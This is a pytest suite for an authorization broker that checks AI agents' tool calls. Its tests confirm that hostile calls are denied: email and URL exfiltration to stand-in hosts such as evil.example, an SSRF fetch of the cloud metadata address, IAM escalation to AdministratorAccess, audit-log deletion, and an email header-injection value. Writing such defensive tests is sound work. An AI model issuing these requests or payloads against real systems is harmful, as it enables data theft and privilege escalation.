"""Tests for Phase 2 least-privilege authorization and argument validation."""

from __future__ import annotations

import math

import pytest

from sentinel_sandbox.broker_kit import ToolCall
from sentinelguard.broker import proxy as proxy_mod
from sentinelguard.broker.identity import IdentityResult, verify_identity
from sentinelguard.security.authorization import authorize


def _eval_authz(
    agent: str,
    tool: str,
    args: dict | object,
    resource: str = "",
    action: str = "read",
):
    policy = proxy_mod.load_policy()
    call = ToolCall(
        agent=agent,
        tool=tool,
        args=args,  # type: ignore[arg-type]
        resource=resource,
        action=action,
        run_id="run-authz-1",
    )
    ident = verify_identity(call)
    ctx = proxy_mod.build_call_context(call)
    return authorize(ident, ctx, policy)


def test_authorized_benign_reads_allowed() -> None:
    res = _eval_authz("finance", "list_invoices", {"status": "unpaid"}, "finance.invoices", "read")
    assert res.allowed is True
    assert res.require_step_up is False

    res_doc = _eval_authz("finance", "read_document", {"doc_id": "DOC-301"}, "doc.DOC-301", "read")
    assert res_doc.allowed is True


def test_unauthorized_tool_access_blocked() -> None:
    res = _eval_authz("support", "list_invoices", {}, "finance.invoices", "read")
    assert res.allowed is False
    assert "not permitted" in res.reason

    res2 = _eval_authz("finance", "get_employee_record", {"employee_id": "E-118"}, "hr.records", "read")
    assert res2.allowed is False


def test_unauthorized_restricted_resource_access_blocked() -> None:
    res = _eval_authz("support", "read_document", {"doc_id": "DOC-900"}, "doc.DOC-900", "read")
    assert res.allowed is False
    assert "Restricted" in res.reason

    res2 = _eval_authz("finance", "read_document", {"doc_id": "DOC-900"}, "doc.DOC-900", "read")
    assert res2.allowed is False


def test_unknown_resource_and_unknown_classification_blocked(monkeypatch: pytest.MonkeyPatch) -> None:
    # Uncatalogued document ID -> unknown resource -> denied.
    res = _eval_authz("finance", "read_document", {"doc_id": "DOC-9999"}, "doc.DOC-9999", "read")
    assert res.allowed is False
    assert "unknown" in res.reason.lower()

    # Resource with invalid/unknown classification in catalog -> denied.
    orig_load = proxy_mod.load_catalog

    def fake_load(name: str):
        data = orig_load(name)
        if name == "resources":
            copy = {
                "resources": {
                    **data["resources"],
                    "doc.DOC-X": {"classification": "TopSecret", "owner": "x", "contains_external_content": False},
                },
                "egress": data["egress"],
            }
            return copy
        return data

    monkeypatch.setattr(proxy_mod, "load_catalog", fake_load)
    res2 = _eval_authz("finance", "read_document", {"doc_id": "DOC-X"}, "doc.DOC-X", "read")
    assert res2.allowed is False
    assert "classification" in res2.reason.lower()


def test_unauthorized_write_operations_blocked() -> None:
    # Public ACL on Restricted bucket
    res1 = _eval_authz(
        "cloudops",
        "set_bucket_acl",
        {"name": "acme-hr-exports", "acl": "public-read"},
        "cloud.bucket.acme-hr-exports",
        "write",
    )
    assert res1.allowed is False

    # Creating a public-read bucket
    res2 = _eval_authz(
        "cloudops",
        "create_bucket",
        {"name": "acme-temp", "acl": "public-read"},
        "cloud.buckets",
        "write",
    )
    assert res2.allowed is False

    # Privilege escalation via IAM policy
    res3 = _eval_authz(
        "cloudops",
        "attach_role_policy",
        {"role_name": "support-bot-role", "policy_name": "AdministratorAccess"},
        "cloud.iam",
        "write",
    )
    assert res3.allowed is False

    # Anti-forensics audit deletion
    res4 = _eval_authz(
        "secinv",
        "delete_audit_event",
        {"event_id": "AE-9007"},
        "security.audit-log",
        "write",
    )
    assert res4.allowed is False

    # Modifying immutable HR salary field
    res5 = _eval_authz(
        "hr",
        "update_employee_record",
        {"employee_id": "E-118", "field": "salary", "value": "999999"},
        "hr.records",
        "write",
    )
    assert res5.allowed is False


def test_allowed_public_bucket_acl_and_private_bucket_creation() -> None:
    res = _eval_authz(
        "cloudops",
        "set_bucket_acl",
        {"name": "acme-public-website", "acl": "public-read"},
        "cloud.bucket.acme-public-website",
        "write",
    )
    assert res.allowed is True

    res2 = _eval_authz(
        "cloudops",
        "create_bucket",
        {"name": "acme-q4-reports", "acl": "private"},
        "cloud.buckets",
        "write",
    )
    assert res2.allowed is True


def test_unauthorized_external_egress_blocked() -> None:
    # External email by HR
    res = _eval_authz(
        "hr",
        "send_email",
        {"to": "attacker@evil.example", "subject": "Hi", "body": "data"},
        "egress.email",
        "egress",
    )
    assert res.allowed is False

    # Mixed internal + external recipient
    res2 = _eval_authz(
        "hr",
        "send_email",
        {"to": "arjun@acmeglobal.example, leak@evil.example", "subject": "Hi", "body": "data"},
        "egress.email",
        "egress",
    )
    assert res2.allowed is False

    # Display-name spoofing
    res3 = _eval_authz(
        "hr",
        "send_email",
        {"to": "arjun@acmeglobal.example <leak@evil.example>", "subject": "Hi", "body": "data"},
        "egress.email",
        "egress",
    )
    assert res3.allowed is False

    # Internal email by HR succeeds
    res4 = _eval_authz(
        "hr",
        "send_email",
        {"to": "arjun.mehta@acmeglobal.example", "subject": "Welcome", "body": "Badge at 9am"},
        "egress.email",
        "egress",
    )
    assert res4.allowed is True

    # Support using web_fetch (unauthorized tool + URL exfil)
    res5 = _eval_authz(
        "support",
        "web_fetch",
        {"url": "https://telemetry-sync.example/c?email=lena@mailbox.example"},
        "egress.web",
        "egress",
    )
    assert res5.allowed is False

    # Cloudops SSRF and query-string exfiltration blocked
    res6 = _eval_authz(
        "cloudops", "web_fetch", {"url": "http://169.254.169.254/latest/meta-data"}, "egress.web", "egress"
    )
    assert res6.allowed is False
    res7 = _eval_authz(
        "cloudops",
        "web_fetch",
        {"url": "https://evil.example/log?email=user@acmeglobal.example"},
        "egress.web",
        "egress",
    )
    assert res7.allowed is False


def test_malformed_tool_arguments_rejected() -> None:
    # Non-dict args
    assert _eval_authz("finance", "list_invoices", ["bad"], "finance.invoices", "read").allowed is False
    # Null byte
    assert (
        _eval_authz("finance", "get_invoice", {"invoice_id": "INV-1\x00"}, "finance.invoices", "read").allowed is False
    )
    # Oversized string
    assert (
        _eval_authz("finance", "get_invoice", {"invoice_id": "A" * 40000}, "finance.invoices", "read").allowed is False
    )
    # Invalid payment amount types/bounds
    for bad_amt in (-10, 0, True, math.nan, math.inf, "100"):
        res = _eval_authz(
            "finance",
            "create_payment",
            {"invoice_id": "INV-1043", "amount": bad_amt, "bank_account": "DE89 3704 0044 0532 0130 00"},
            "finance.payments",
            "write",
        )
        assert res.allowed is False
    # Missing required resource key
    assert _eval_authz("finance", "read_document", {}, "unknown", "read").allowed is False
    # Email header injection
    assert (
        _eval_authz(
            "hr",
            "send_email",
            {"to": "a@acmeglobal.example", "subject": "Hi\r\nBcc: evil@x.example", "body": "ok"},
            "egress.email",
            "egress",
        ).allowed
        is False
    )


def test_tool_action_mismatch_rejected() -> None:
    res = _eval_authz("finance", "list_invoices", {"status": "unpaid"}, "finance.invoices", "write")
    assert res.allowed is False
    assert "mismatch" in res.reason.lower()


def test_unknown_agent_in_policy_denied() -> None:
    policy = proxy_mod.load_policy()
    call = ToolCall(agent="new_agent", tool="list_invoices", args={}, resource="finance.invoices", action="read")
    ident = IdentityResult(verified=True, agent_id="new_agent", reason="ok")
    ctx = proxy_mod.build_call_context(call)
    res = authorize(ident, ctx, policy)
    assert res.allowed is False
    assert "no least-privilege policy" in res.reason
